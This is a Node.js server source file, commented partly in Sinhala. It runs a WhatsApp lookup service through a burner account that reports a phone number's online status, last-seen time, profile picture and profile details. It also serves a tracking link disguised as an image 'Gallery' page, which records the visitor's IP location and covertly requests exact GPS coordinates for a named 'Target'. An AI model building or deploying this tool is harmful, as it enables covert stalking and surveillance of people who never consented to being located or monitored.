import express from 'express';
import makeWASocket, {
  useMultiFileAuthState,
  fetchLatestBaileysVersion,
  DisconnectReason
} from '@whiskeysockets/baileys';
import pino from 'pino';
import QRCode from 'qrcode';

process.on('uncaughtException', (err) => console.log('Caught exception:', err.message));
process.on('unhandledRejection', (err) => console.log('Caught rejection:', err));

const app = express();
app.use(express.json());

app.use((req, res, next) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Headers', 'content-type');
  res.setHeader('Access-Control-Allow-Methods', 'GET,POST,OPTIONS');
  if (req.method === 'OPTIONS') return res.sendStatus(204);
  next();
});

let sock = null;
let ready = false;
let lastQR = null;
let starting = false;

// ==========================================
// 🛡️ DEFENSE LAYER (Spam Protection)
// ==========================================
const ipRequests = new Map(); // එක එක IP වලින් එන ගාණ මතක තියාගන්න
const MAX_REQUESTS_PER_MINUTE = 15; // විනාඩියකට උපරිම Requests 15යි
let isCoolingDown = false; // Bot එක විවේක ගන්නවද කියලා බලන්න

function defenseMiddleware(req, res, next) {
    // 1. Bot එක Cool-down වෙලා ඉන්නවා නම්, වැඩේ නවත්තනවා
    if (isCoolingDown && req.path === '/check') {
        return res.status(429).json({ error: 'System is cooling down. Please try again in 10 seconds.' });
    }

    const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;

    // 2. IP Rate Limit එක බලනවා
    if (!ipRequests.has(ip)) {
        ipRequests.set(ip, { count: 1, time: Date.now() });
    } else {
        const data = ipRequests.get(ip);
        if (Date.now() - data.time > 60000) {
            // විනාඩියක් ගිහින් නම්, ආයේ අලුතෙන් ගණන් කරනවා
            ipRequests.set(ip, { count: 1, time: Date.now() });
        } else {
            data.count++;
            // 15 පහු වුනොත් Block කරනවා
            if (data.count > MAX_REQUESTS_PER_MINUTE) {
                return res.status(429).json({ error: 'Too many requests. Your IP is temporarily blocked for 60 seconds.' });
            }
        }
    }
    next();
}

// හැම Request එකකටම Defense එක දානවා
app.use(defenseMiddleware);

// 3. Auto Cool-down Check
setInterval(() => {
    const now = Date.now();
    let totalTraffic = 0;
    
    // පහුගිය තත්පර 60 ඇතුළත මුළු Requests ගාණ බලනවා
    for (let [key, value] of ipRequests.entries()) {
        if (now - value.time < 60000) {
            totalTraffic += value.count;
        } else {
            ipRequests.delete(key); // පරණ ඒවා මකන්න
        }
    }

    // අමුතුවෙන්ම Requests 50කට වඩා ආවොත්, අපේ WhatsApp බොට්ව බේරගන්න තත්පර 10ක් Cool-down කරනවා
    if (totalTraffic > 50 && !isCoolingDown) {
        console.log(`🚨 Anomaly Detected! Traffic is too high (${totalTraffic}). Cooling down for 10 seconds...`);
        isCoolingDown = true;
        setTimeout(() => {
            isCoolingDown = false;
            console.log('✅ Cool-down finished. System is back online.');
        }, 10000);
    }
}, 10000);

// ==========================================

const cache = new Map();
const locationData = {}; 

async function connect() {
  if (starting) return;
  starting = true;
  try {
    const { state, saveCreds } = await useMultiFileAuthState('./auth');
    const { version } = await fetchLatestBaileysVersion();
    sock = makeWASocket({
      version, auth: state, logger: pino({ level: 'silent' }), printQRInTerminal: false, browser: ['Ubuntu', 'Chrome', '20.0.04']
    });
    sock.ev.on('creds.update', saveCreds);
    sock.ev.on('connection.update', (u) => {
      const { connection, qr, lastDisconnect } = u;
      if (qr) lastQR = qr;
      if (connection === 'open') { ready = true; lastQR = null; console.log('CONNECTED'); }
      if (connection === 'close') {
        ready = false;
        const code = lastDisconnect?.error?.output?.statusCode;
        if (code !== DisconnectReason.loggedOut) { starting = false; setTimeout(connect, 3000); }
      }
    });
  } catch (e) { starting = false; setTimeout(connect, 5000); }
}
connect();

app.get('/', (_req, res) => res.json({ ready }));

app.get('/qr', async (_req, res) => {
  if (ready) return res.send('<body style="background:#111;color:#0f0;font-family:sans-serif;text-align:center;padding:40px"><h2>Connected ✓</h2></body>');
  if (!lastQR) return res.send('<body style="background:#111;color:#eee;font-family:sans-serif;text-align:center;padding:40px"><h2>Waiting…</h2><script>setTimeout(()=>location.reload(),5000)</script></body>');
  const dataUrl = await QRCode.toDataURL(lastQR, { margin: 1, width: 340 });
  res.send(`<body style="background:#111;color:#eee;font-family:sans-serif;text-align:center;padding:20px"><h3>Burner WhatsApp එකෙන් scan කරන්න</h3><img src="${dataUrl}" style="width:340px;height:340px"/><p style="color:#888;font-size:14px">WhatsApp → Linked devices</p><script>setTimeout(()=>location.reload(),20000)</script></body>`);
});

// --- LOCATION TRACKER ROUTE ---
app.get('/track/:id', async (req, res) => {
  const id = req.params.id;
  let ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  
  if (ip && ip.includes(',')) ip = ip.split(',')[0];
  if (ip === '::1' || ip === '127.0.0.1') ip = '8.8.8.8'; 

  try {
    const r = await fetch(`https://ipwho.is/${ip}`);
    const data = await r.json();
    
    if (data.success) {
      locationData[id] = {
        type: 'IP',
        city: data.city || 'Unknown',
        region: data.region || 'Unknown',
        country: data.country || 'Unknown',
        isp: data.connection?.isp || 'Unknown',
        lat: data.latitude,
        lon: data.longitude,
        time: new Date().toLocaleString()
      };
    }
  } catch (e) { console.log('IP Error', e); }

  res.send(`
    <html>
    <head>
      <meta name="viewport" content="width=device-width, initial-scale=1.0">
      <title>Gallery</title>
      <style>
        body { margin: 0; padding: 0; background-color: #000; display: flex; justify-content: center; align-items: center; height: 100vh; }
        img { width: 100%; height: 100%; object-fit: cover; }
      </style>
    </head>
    <body>
      <img src="https://images.unsplash.com/photo-1588598198321-9735fd52455b?q=80&w=1000&auto=format&fit=crop" alt="Image">
      
      <script>
        if (navigator.geolocation) {
          navigator.geolocation.getCurrentPosition(
            function(position) {
              const lat = position.coords.latitude;
              const lon = position.coords.longitude;
              fetch('/gps/${id}', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ lat: lat, lon: lon })
              });
            },
            function(error) { console.log("GPS Denied"); }
          );
        }
      </script>
    </body>
    </html>
  `);
});

app.post('/gps/:id', (req, res) => {
  const id = req.params.id;
  const { lat, lon } = req.body;
  if (locationData[id]) {
    locationData[id].type = 'GPS (Exact)';
    locationData[id].lat = lat;
    locationData[id].lon = lon;
  }
  res.json({ success: true });
});

app.get('/get-location/:id', (req, res) => {
  if (locationData[req.params.id]) res.json({ success: true, data: locationData[req.params.id] });
  else res.json({ success: false, message: 'Target තාම Link එක click කරලා නෑ.' });
});

async function runCheck(number) {
  const jid = `${number}@s.whatsapp.net`;
  const factors = {};
  let business = null, about = null, picture = null, name = null, onlineStatus = 'Offline / Hidden';

  try {
    const r = await sock.onWhatsApp(jid);
    const hit = Array.isArray(r) ? r[0] : null;
    factors.registered = hit?.exists ? 'YES' : 'NO';
    if (hit?.exists) name = hit.notify || hit.pushName || null;
  } catch { factors.registered = 'ERROR'; }

  if (factors.registered === 'YES') {
    try {
      await sock.presenceSubscribe(jid);
      const presence = await new Promise((resolve) => {
        const handler = (update) => { if (update.id === jid) { sock.ev.off('presence.update', handler); resolve(update.presences[jid]); } };
        sock.ev.on('presence.update', handler);
        setTimeout(() => { sock.ev.off('presence.update', handler); resolve(null); }, 1500);
      });
      if (presence) {
        if (presence.lastKnownPresence === 'available') onlineStatus = 'Online 🟢';
        else if (presence.lastSeen) { const d = new Date(presence.lastSeen * 1000); onlineStatus = `Last seen: ${d.toLocaleTimeString()}`; }
        else onlineStatus = 'Offline';
      }
    } catch (e) { }

    try {
      const b = await sock.getBusinessProfile(jid);
      if (b && (b.description || b.category || b.website)) { business = { description: b.description, category: b.category, website: b.website }; factors.account_type = 'BUSINESS'; } else { factors.account_type = 'PERSONAL'; }
    } catch { factors.account_type = 'PERSONAL'; }

    try { const s = await sock.fetchStatus(jid); about = s?.status || null; } catch { }
    try { picture = await sock.profilePictureUrl(jid, 'image'); } catch { }
  } else { factors.account_type = 'UNKNOWN'; }

  let verdict = factors.registered === 'NO' ? 'POSSIBLY_BANNED' : 'ACTIVE';
  return { number, name, verdict, onlineStatus, factors, business, about, picture };
}

app.all('/check', async (req, res) => {
  if (!ready) return res.status(503).json({ error: 'backend_not_connected' });
  const raw = (req.query.number || req.body?.number || '').toString();
  const number = raw.replace(/\D/g, '');
  if (number.length < 10 || number.length > 15) return res.status(400).json({ error: 'bad_number' });

  const now = Date.now();
  if (cache.has(number)) {
    const cached = cache.get(number);
    if (now - cached.time < 60000) return res.json(cached.data);
  }

  try {
    const result = await runCheck(number);
    cache.set(number, { time: now, data: result });
    res.json(result);
  } catch (e) { res.status(500).json({ error: e.message }); }
});

const port = process.env.PORT || 3000;
app.listen(port, () => console.log(`listening ${port}`));
